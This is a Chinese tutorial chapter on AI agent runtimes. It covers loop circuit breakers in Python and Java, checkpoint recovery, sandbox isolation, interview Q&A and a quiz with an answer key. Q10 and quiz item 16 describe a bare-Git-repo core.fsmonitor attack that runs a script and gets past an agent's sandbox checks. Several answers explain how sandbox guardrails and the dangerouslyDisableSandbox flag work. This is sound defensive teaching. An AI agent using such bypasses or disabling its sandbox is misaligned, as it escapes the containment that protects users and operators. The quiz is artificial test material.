### 9.6.1 上下文溢出熔断

当上下文压缩系统（参见第7章 6.12）也无法阻止 Context 增长时,Loop 必须有 **熔断机制**——宁可终止任务,也不能让 Context 溢出导致 API 报错或输出质量崩溃。

```python
class LoopCircuitBreaker:
    """Agent Loop 熔断器"""

    def __init__(self):
        self.max_turns = 20               # 最大轮次
        self.max_context_tokens = 120000  # Context 上限（留 20% 安全余量）
        self.max_tool_errors = 3          # 同一工具连续失败上限
        self.max_total_errors = 5         # 全局错误上限
        self.max_cost_usd = 5.0           # 单任务成本上限

    def check(self, state) -> tuple[bool, str]:
        """返回 (是否熔断, 原因)"""
        if state.turn >= self.max_turns:
            return True, f"超过最大轮次 {self.max_turns}"

        if state.context_tokens > self.max_context_tokens:
            return True, f"Context 超过熔断阈值 {self.max_context_tokens}"

        if state.consecutive_tool_errors >= self.max_tool_errors:
            return True, f"工具连续失败 {self.max_tool_errors} 次"

        if state.total_errors >= self.max_total_errors:
            return True, f"全局错误累计 {self.max_total_errors} 次"

        if state.cost_usd >= self.max_cost_usd:
            return True, f"任务成本超过 ${self.max_cost_usd}"

        return False, ""

    def handle_circuit_break(self, reason: str, state):
        """熔断时的处理逻辑"""
        print(f"⚠️ Agent Loop 熔断: {reason}")
        # 1. 保存当前状态（用于恢复）
        state.save_checkpoint()
        # 2. 通知用户
        return {
            "status": "circuit_broken",
            "reason": reason,
            "turn": state.turn,
            "checkpoint_id": state.checkpoint_id,
            "suggestion": "任务已暂停,可从 checkpoint 恢复或调整参数后重试"
        }
```

```java
class LoopCircuitBreaker {
    int maxTurns = 20;
    int maxContextTokens = 120000;
    int maxToolErrors = 3;
    int maxTotalErrors = 5;
    double maxCostUsd = 5.0;

    public CheckResult check(LoopState state) {
        if (state.turn >= maxTurns)
            return new CheckResult(true, "超过最大轮次 " + maxTurns);
        if (state.contextTokens > maxContextTokens)
            return new CheckResult(true, "Context 超过熔断阈值 " + maxContextTokens);
        if (state.consecutiveToolErrors >= maxToolErrors)
            return new CheckResult(true, "工具连续失败 " + maxToolErrors + " 次");
        if (state.totalErrors >= maxTotalErrors)
            return new CheckResult(true, "全局错误累计 " + maxTotalErrors + " 次");
        if (state.costUsd >= maxCostUsd)
            return new CheckResult(true, String.format("任务成本超过 $%.2f", maxCostUsd));
        return new CheckResult(false, "");
    }

    public Map<String, Object> handleCircuitBreak(String reason, LoopState state) {
        System.err.println("⚠️ Agent Loop 熔断: " + reason);
        state.saveCheckpoint();
        return Map.of(
            "status", "circuit_broken",
            "reason", reason,
            "turn", state.turn,
            "checkpointId", state.checkpointId,
            "suggestion", "任务已暂停,可从 checkpoint 恢复"
        );
    }
}

class CheckResult {
    boolean shouldBreak;
    String reason;
    CheckResult(boolean shouldBreak, String reason) {
        this.shouldBreak = shouldBreak;
        this.reason = reason;
    }
}
```

### 9.6.2 对话状态恢复

熔断或异常中断后,用户可能想继续任务。WaLiCode 实现了 **Checkpoint 恢复机制**——将 Loop 状态序列化存储,下次启动时反序列化恢复:

| 状态项 | 存储内容 | 恢复策略 |
| --- | --- | --- |
| **对话历史** | 压缩后的消息列表 | 直接加载,不重新压缩 |
| **工具调用记录** | 每个工具的调用参数和返回结果 | 加载到工作记忆,供 LLM 参考 |
| **任务进度** | 当前步骤索引、已完成步骤、待完成步骤 | 从上次中断处继续执行 |
| **上下文摘要** | 历史压缩生成的摘要 | 作为 system message 注入 |
| **错误上下文** | 最后 N 个错误信息 | 注入上下文,避免重复犯错 |

### 9.6.3 心跳检测与空闲超时

Agent 在执行长任务时,用户可能已经离开。为避免浪费 Token 和算力,Loop 应实现 **心跳检测**:

### 9.6.4 五大稳定性保障总结

| 保障机制 | 解决问题 | 关键参数 | 章节参考 |
| --- | --- | --- | --- |
| **上下文溢出熔断** | Context 无限增长导致 API 报错 | max\_context\_tokens = 120K | ch05 5.12 + 本节 |
| **死循环检测** | 工具反复失败导致 Loop 卡死 | max\_turns = 20, max\_tool\_errors = 3 | ch21 7.2.4 |
| **压缩降级链** | 压缩失败导致历史丢失 | AI→规则→硬截断 | 第7章 6.12.7 |
| **Checkpoint 恢复** | 中断后无法继续任务 | 状态序列化 + 反序列化 | 本节 |
| **心跳检测** | 用户离开后 Agent 继续烧钱 | idle\_timeout = 10min | 本节 8.6.3 |

**生产级 Agent Loop 的核心原则**:宁可提前终止,不可带病运行。熔断不是失败,而是 **主动保护**——保护用户的钱包、保护对话质量、保护系统稳定性。一个会"自己喊停"的 Agent,才是生产可用的 Agent。

📊 本章知识图谱

一条"从执行循环到安全沙箱"的工程化主线：

- **9.1** ：三层嵌套架构——Sandbox 最外层、Runtime 中间层、Agent Loop 最内层（ *全景* ）
- **9.2** ：Agent Loop 六步执行循环与四种 Loop 模式（ *决策* ）
- **9.3** ：Runtime 五层架构与工具注册层（ *基础设施* ）
- **9.4** ：Sandbox 隔离技术全景与 Claude Code 三层纵深防御（ *安全* ）
- **9.5** ：Loop + Runtime + Sandbox 的完整协作流程与职责边界（ *协同* ）
- **9.6** ：生产级稳定性五大保障机制（ *可靠性* ）

🗺️ 系列与关联笔记

- **本篇所属系列**（小傅哥「AI Agent 智能体」）：
  - 第1章 [大模型与 Agent 基础概念](./第1章-大模型与Agent基础概念.md) — LLM、Prompt、Function Calling 基础
  - 第2章 [什么是 AI Agent](./第2章-什么是AIAgent.md) — 感知-决策-行动-观察闭环
  - 第3章 [你的第一个 Agent：天气查询助手](./第3章-你的第一个Agent-天气查询助手.md) — 最简 Agent 循环
  - 第4章 [提示词工程：与 LLM 沟通的语言](./第4章-提示词工程-与LLM沟通的语言.md) — System Prompt 与结构化输出
  - 第5章 [上下文工程：给 LLM 发送的内容](./第5章-上下文工程-给LLM发送的内容.md) — 上下文窗口管理
  - 第6章 [ReAct：让 Agent 学会思考](./第6章-ReAct-让Agent学会思考.md) — 推理循环
  - 第7章 [Agent 的记忆系统](./第7章-Agent的记忆系统.md) — Runtime 记忆管理层的前置知识
  - 第8章 [意图识别与决策中枢](./第8章-意图识别与决策中枢.md) — 上一章
  - **第9章 Agent 运行时：Loop 引擎与沙箱（本篇）**
  - 第10章 [Harness 工程：大脑的工程化外壳](./第10章-Harness工程-大脑的工程化外壳.md) — 下一章
- **站内延伸阅读**：
  - 状态机编排执行流程 → [LangGraph 入门](./LangGraph-入门.md)
  - 容器与虚拟化基础 → [Docker 常用工具配置](./Docker-常用工具配置.md)
  - Agent 的记忆与压缩 → [第7章 Agent 的记忆系统](./第7章-Agent的记忆系统.md)

📋 八股总结 — 面试高频考点

Q1: Agent Loop 的6步执行流程是什么？为什么是循环而不是一次生成？

6步： **感知(Perceive) → 推理(Reason) → 规划(Plan) → 执行(Act) → 观察(Observe) → 评估(Evaluate)** 。  

循环是因为 Agent 需要根据工具返回结果 **动态调整策略**——单次生成无法应对"API返回错误"或"数据格式不符"等真实场景。类比：人是"边做边调整"的，不是"想完一次做完"。每轮工具调用的结果会触发下一轮推理——这就是 **事件驱动** 的本质。

Q2: Runtime 和 Agent Loop 有什么区别？一句话解释？

**Loop 决定"做什么"（决策层），Runtime 决定"怎么做"（基础设施层）** 。  

类比：Loop 是司机决定去哪，Runtime 是汽车提供引擎、导航、刹车；Sandbox 是护栏限制速度和路线。  

Runtime 的五层架构：① LLM管理层（模型路由、Token管理、重试降级）；② 工具注册层（定义、校验、权限、日志）；③ 记忆管理层（短期/长期/工作记忆）；④ 执行调度层（Loop引擎、并发、超时熔断）；⑤ 可观测层（Tracing、Metrics、Logging）。

Q3: Docker 容器和 Firecracker 微虚拟机做 Sandbox 有什么区别？

**Docker** 共享宿主机内核——隔离在进程/文件系统层面，内核漏洞可逃逸。  
**Firecracker** 每个沙箱运行独立内核——内核级隔离，逃逸难度极高。  

代价对比：Docker 启动秒级、资源开销小；Firecracker 启动约125ms、资源开销更大。  

**选型原则** ：金融/医疗等高安全场景选 Firecracker，一般 Web 场景 Docker 够用，不想自建选 E2B/Modal 等云沙箱服务。

Q4: Agent 陷入死循环怎么解决？

**三层防护** ：  

① **Loop 层** ：设置 max\_turns 上限（如20轮），超过直接终止或降级；  
② **Runtime 层** ：熔断机制——同工具连续失败N次后降级或切换策略，设置指数退避重试；  
③ **Sandbox 层** ：超时保护——单个工具调用超过阈值（如30s）自动终止进程。  

类比：① 是方向盘锁定（超圈数停车）；② 是刹车片（连续失败减速）；③ 是断油阀（超时断供）。

Q5: Loop、Runtime、Sandbox 三者的嵌套关系？各层的职责边界？

**嵌套关系** ：Sandbox 在最外层（所有行为在约束下执行），Runtime 在中间层（提供基础设施），Agent Loop 在最内层（决策循环）。  

**职责边界** ：  
① Agent 该做什么决策？→ **Agent Loop** （LLM 推理决定下一步行动）；  
② 工具参数是否合法？→ **Runtime 工具注册层** （校验类型、值域、必填项）；  
③ 调用是否有权限？→ **Runtime 权限控制层** （角色权限矩阵 + 审批机制）；  
④ 代码在哪里执行？→ **Sandbox** （创建隔离环境、限制资源）；  
⑤ 历史对话太长怎么办？→ **Runtime 记忆管理层** （滑动窗口压缩 + 摘要替代）。

Q6: ReAct、ReWOO、LLM Compiler、Reflexion 四种 Loop 模式的核心区别？

**ReAct** ：推理+行动交替循环——灵活可解释，但每轮都调LLM，Token消耗大。  
**ReWOO** ：规划→执行→求解三阶段——减少LLM调用次数，但规划不可动态调整。  
**LLM Compiler** ：并行执行多个工具——效率高延迟低，但依赖之间不可并行。  
**Reflexion** ：执行后反思自我纠正——自我进化持续改进，但反思轮次可能过多。  

面试要点：80%场景 ReAct 够用；需要减少 LLM 调用选 ReWOO；追求效率选 LLM Compiler；需要自我纠正选 Reflexion。

Q7: 生产环境 Agent Loop 的五大稳定性保障机制是什么？

**① 上下文溢出熔断** ：Context 超过阈值（如 120K token）自动终止,防止 API 报错。  
**② 死循环检测** ：max\_turns 上限 + 同工具连续失败上限,防止 Loop 卡死。  
**③ 压缩降级链** ：AI 摘要→规则摘要→硬截断,确保压缩始终有结果（参见 第7章 6.12.7）。  
**④ Checkpoint 恢复** ：序列化 Loop 状态,中断后可从断点恢复任务。  
**⑤ 心跳检测** ：空闲超时自动暂停,防止用户离开后 Agent 继续烧钱。  

**核心原则**:宁可提前终止,不可带病运行。熔断是主动保护,不是失败。

Q8: Claude Code 的三层纵深防御架构是什么？每层的作用？

**① 命令安全检查（应用级静态分析）** ：23+ 安全验证器 + Tree-sitter AST 解析，检测命令注入、Shell 元字符、混淆标志等。复合命令拆分上限 50 子命令防 ReDoS。  
**② 权限决策引擎（沙箱入口）** ：`shouldUseSandbox()` 三步决策——沙箱是否启用 → 是否显式禁用 → 是否在排除列表。三种模式：auto-allow（自动执行）/ regular（需确认）/ disabled（不使用沙箱）。  
**③ OS 沙箱执行（系统级隔离）** ：macOS 用 Seatbelt（sandbox-exec），Linux 用 Bubblewrap + seccomp。文件系统三级控制（可写/只读/屏蔽）+ 网络代理 + 域名白名单。  

**纵深防御的核心** ：三层中任何一层都可独立阻断威胁。即使第一层漏过某条恶意命令，第二层可以降级为需确认，第三层可以在 OS 级别隔离其影响。

Q9: Claude Code 的网络隔离是如何实现的？为什么不用直接禁用网络？

Claude Code 使用 **代理 + 域名白名单** 而非直接禁网：  

**HTTP 代理** （MITM）：拦截 HTTP 请求，只放行 `allowedDomains` 中的域名（如 npm registry）。  
**SOCKS 代理** ：拦截 TCP 连接，非白名单域名直接拒绝。  
**seccomp** ：阻断 Unix Domain Sockets（防 `/var/run/docker.sock` 逃逸）。  

**不禁网的原因** ：Agent 需要正常开发能力——`npm install`、`pip install`、`git clone` 都需要网络。直接禁网会让 Agent 失去实用性。代理 + 白名单实现了 **最小权限网络**——该放的放，该挡的挡。

Q10: 什么是裸 Git 仓库攻击？Claude Code 如何防御？

**攻击原理** ：攻击者创建一个裸 Git 仓库，设置 `core.fsmonitor` 指向恶意脚本。当 Agent 在该仓库中执行 `git status` 时，Git 自动执行 `core.fsmonitor` 指定的脚本——绕过沙箱的命令安全检查（因为这不是 Agent 生成的命令，而是 Git 自己执行的）。  

**Claude Code 防御** ：`scrubBareGitRepoFiles()` 在进入沙箱前扫描并清除裸 Git 仓库的危险配置。这是 **针对真实攻击向量的深度防御**——不仅检查 Agent 生成的命令，还防御第三方工具被利用的间接执行。

Q11: Claude Code 的权限系统为什么不是一个函数，而是一个系统？

**设计原因** ：单一权限检查函数无法应对多维度威胁。Claude Code 的权限系统由 20+ 个模块组成，每个模块单一职责：  
① **bashClassifier** ：命令分类器，判断命令安全性  
② **shadowedRuleDetection** ：检测用户规则是否被更高优先级规则覆盖  
③ **denialTracking** ：记录被拒绝的命令，避免重复弹窗  
④ **permissionExplainer** ：向用户解释拦截原因  
⑤ **bypassPermissionsKillswitch** ：紧急熔断，一键禁用所有权限绕过  

**面试要点** ：权限不是一个函数，而是一个系统。设计原则是 **关注点分离**——每个模块独立测试、可组合使用。

Q12: Claude Code 如何通过 Prompt 引导 LLM 正确使用沙箱？

Claude Code 的 System Prompt 明确引导： *“默认应在沙箱内运行命令；除非特定条件，否则不要设置 dangerouslyDisableSandbox: true”* 。这条规则让 LLM 生成的命令 **从源头走沙箱路径** ，而不是等命令生成后再拦截。  

关键设计：`dangerouslyDisableSandbox` 需显式声明，且 **逐个重置回沙箱**——不会因为一次禁用就永久绕过。这是 **Prompt Engineering 与 Safety Engineering 交叉** 的典型案例。

单选题

1\. Agent Loop 的六步执行流程顺序是？

A Perceive → Act → Reason → Plan → Observe → Evaluate

B Perceive → Reason → Plan → Act → Observe → Evaluate

C Reason → Plan → Act → Observe → Evaluate → Perceive

D Plan → Perceive → Reason → Act → Observe → Evaluate

**解析：** 标准 Agent Loop 六步流程为：感知(Perceive) → 推理(Reason) → 规划(Plan) → 执行(Act) → 观察(Observe) → 评估(Evaluate)。这是一个事件驱动的循环，每轮工具调用结果触发下一轮推理。

单选题

2\. Loop、Runtime、Sandbox 三者的嵌套关系是？

A Loop 在最外层，Runtime 在中间层，Sandbox 在最内层

B Runtime 在最外层，Sandbox 在中间层，Loop 在最内层

C Sandbox 在最外层，Runtime 在中间层，Loop 在最内层

D 三者并列，无嵌套关系

**解析：** Sandbox 在最外层（所有 Agent 行为最终都在某个隔离环境中执行），Runtime 在中间层（为 Loop 提供基础设施），Agent Loop 在最内层（是 Runtime 中的逻辑循环）。

单选题

3\. Firecracker 微虚拟机与 Docker 容器的主要区别是？

A Firecracker 更轻量，启动更快

B Docker 提供内核级隔离，Firecracker 只隔离进程

C Firecracker 每个沙箱运行独立内核，Docker 共享宿主机内核

D 两者隔离级别相同，只是实现方式不同

**解析：** Docker 容器共享宿主机内核，隔离在进程和文件系统层面。Firecracker 每个微虚拟机运行独立内核，提供内核级隔离，逃逸难度极高。Firecracker 启动约125ms，比传统VM快，但比Docker慢。

多选题

4\. Agent Loop 的常见设计陷阱有哪些？（多选）

A 死循环：工具永远失败但 LLM 一直重试

B Token 爆炸：每轮把全部历史塞入 Context Window

C 幻觉工具调用：LLM 调用不存在或参数错误的工具

D 并行过多：同时调用太多工具导致超时

**解析：** 三大陷阱：① 死循环——工具连续失败但Agent不停重试（对策：max\_turns + 错误重试退避）；② Token 爆炸——每轮重复全部历史（对策：滑动窗口压缩 + 摘要替代）；③ 幻觉工具调用——LLM 调用不存在的工具或传错参数（对策：Runtime 层参数校验）。

单选题

5\. Agent Loop 中 max\_turns 参数的主要作用是？

A 限制每轮工具调用的最大次数

B 限制 Agent 循环的最大迭代轮数

C 限制 LLM 的最大 Token 输出

D 限制 Agent 的最大运行时间

**解析：** max\_turns 限制 Agent 循环的最大迭代轮数（如设为 20，则 Agent 最多循环 20 轮后强制停止）。这是防止死循环和成本失控的硬性兜底措施，与超时限制（timeout）配合使用。

单选题

6\. Runtime 层的核心职责不包括以下哪项？

A 管理 Agent 生命周期（启动、暂停、恢复、终止）

B 提供工具执行环境（文件系统、进程、网络）

C 执行 LLM 推理计算（前向传播）

D 资源配额管理（CPU、内存、时间限制）

**解析：** Runtime 层负责 Agent 生命周期管理、工具执行环境和资源配额，但不执行 LLM 推理计算。LLM 推理由模型服务端（如 OpenAI API、本地 vLLM）完成，Runtime 只负责调用 API 并处理响应。

单选题

7\. WaLiCode 的五层权限递进系统中，第一层是？

A 规则引擎匹配（正则 + 关键词）

B Bash AST 分析（解析命令结构）

C AI 安全审判（LLM 判断风险）

D 用户审批（Human-in-the-Loop）

**解析：** 五层权限递进为：① Bash AST 分析（解析命令结构，识别危险操作）→ ② 规则引擎匹配 → ③ AI 安全审判 → ④ 用户审批 → ⑤ 熔断器。从自动到人工，从快速到审慎，分层递进。

多选题

8\. 沙箱隔离的常见实现方式有哪些？（多选）

A Docker 容器隔离（进程+文件系统级）

B Firecracker 微虚拟机（内核级隔离）

C WASM 沙箱（内存安全+快速启动）

D gVisor 系统调用拦截（内核接口级）

**解析：** 四种主流沙箱方案：Docker（进程级，共享内核）、Firecracker（微VM，独立内核，AWS Lambda 使用）、WASM（内存安全，毫秒级启动，适合轻量任务）、gVisor（拦截系统调用，Google 设计）。隔离级别从低到高：Docker < gVisor < WASM < Firecracker。

单选题

9\. Agent Loop 中“滑动窗口压缩”策略的核心思想是？

A 只保留最近 N 轮对话历史，更早的丢弃

B 只保留最近 N 轮对话，更早的用摘要替代

C 只保留工具调用结果，丢弃对话内容

D 把所有历史压缩成单个摘要

**解析：** 滑动窗口压缩：保留最近 N 轮完整对话（保证近期上下文不丢失），更早的历史用摘要替代（保留关键信息但大幅减少 Token）。这是 Token 爆炸问题的标准解决方案，兼顾上下文完整性和 Token 效率。

单选题

10\. 以下哪个不是 Loop Engineering 的核心原则？

A 事件驱动：工具结果触发下一轮推理，而非固定间隔

B 可中断：用户随时可以暂停或终止 Agent 循环

C 无状态：每轮循环独立，不依赖前轮结果

D 可观测：每一步都有日志和 trace，可回放调试

**解析：** Loop Engineering 的核心原则包括事件驱动、可中断、可观测，但不包括“无状态”。恰恰相反，Agent Loop 是有状态的——每轮循环依赖前轮结果（工具输出、推理结论），状态在轮次间传递。无状态设计会破坏 Agent 的连贯推理能力。

多选题

11\. Coding Agent（如 Claude Code）的 Harness 参数包括哪些？（多选）

A allowedTools：允许使用的工具白名单

B max-turns：最大循环轮数

C model：指定使用的 LLM 模型

D systemPrompt：系统提示词约束 Agent 行为

**解析：** Claude Code 的 Harness 参数：allowedTools（工具白名单，如只允许读文件不允许写）、max-turns（循环上限，防止死循环）、model（模型选择，影响能力和成本）、systemPrompt（行为约束，如“只能修改 src/ 目录下的文件”）。四个参数共同构成 Agent 的安全约束体系。

单选题

12\. OpenAI Codex 的“异步任务模式”相比同步交互的最大优势是？

A 可以同时处理多个用户请求

B 用户提交任务后无需等待，完成后通知

C 可以使用更强的模型（AI-4 vs AI-3.5）

D 成本更低，因为非实时处理

**解析：** 异步任务模式的最大优势是用户体验——用户提交任务后可以去做别的事，Agent 在云端自主执行（通常需要几分钟到几十分钟），完成后通知用户。这适合复杂编码任务（如“重构这个模块”），用户不需要盯着屏幕等。

单选题

13\. Claude Code 的三层纵深防御架构中，第一层“命令安全检查”的核心作用是？

A 在 OS 级别隔离命令执行环境

B 在命令进入沙箱前做应用级静态分析，检测注入和危险命令

C 决定命令是否需要用户确认

D 限制命令的 CPU 和内存使用

**解析：** 第一层“命令安全检查”是应用级静态分析——用 23+ 安全验证器和 Tree-sitter AST 解析，在命令进入沙箱前检测命令注入、Shell 元字符、混淆标志等。第二层是权限决策（shouldUseSandbox），第三层是 OS 沙箱执行（Seatbelt/Bubblewrap）。

多选题

14\. Claude Code 的 OS 沙箱在 Linux 上使用 Bubblewrap + seccomp，以下哪些是该方案的能力？（多选）

A 通过挂载命名空间实现文件系统三级控制（可写/只读/屏蔽）

B 通过 seccomp 阻断 Unix Domain Sockets（防 Docker Socket 逃逸）

C 通过 HTTP/SOCKS 代理 + 域名白名单实现网络隔离

D 通过 cgroups 限制 CPU 和内存使用

**解析：** Bubblewrap 提供挂载命名空间（文件系统隔离），seccomp 过滤系统调用（阻断 Unix Domain Sockets），HTTP/SOCKS 代理实现网络白名单。CPU/内存限制不是 Bubblewrap 的职责，由进程级资源限制（ulimit/cgroups）单独处理。

单选题

15\. Claude Code 为什么使用“代理 + 域名白名单”而不是直接禁用网络？

A 直接禁网会影响 Agent 性能

B 代理比禁网更安全

C Agent 需要 npm install、git clone 等正常开发能力，禁网会让 Agent 失去实用性

D 法律要求必须使用代理

**解析：** Agent 需要正常开发能力——npm install、pip install、git clone 都需要网络。直接禁网会让 Agent 失去实用性。代理 + 白名单实现“最小权限网络”：该放的放（npm registry），该挡的挡（evil.com），兼顾安全和可用性。

单选题

16\. 裸 Git 仓库攻击（core.fsmonitor）的威胁在于？

A Git 会自动执行 core.fsmonitor 指定的脚本，绕过沙箱命令检查

B Git 会删除项目文件

C Git 会泄露用户凭据到远程仓库

D Git 会修改沙箱配置文件

**解析：** 攻击者设置裸 Git 仓库的 core.fsmonitor 指向恶意脚本，当 Agent 执行 git status 时，Git 自动执行该脚本——这不是 Agent 生成的命令，而是 Git 自己执行的，因此绕过了沙箱的命令安全检查。Claude Code 用 scrubBareGitRepoFiles() 在进入沙箱前清除危险配置。

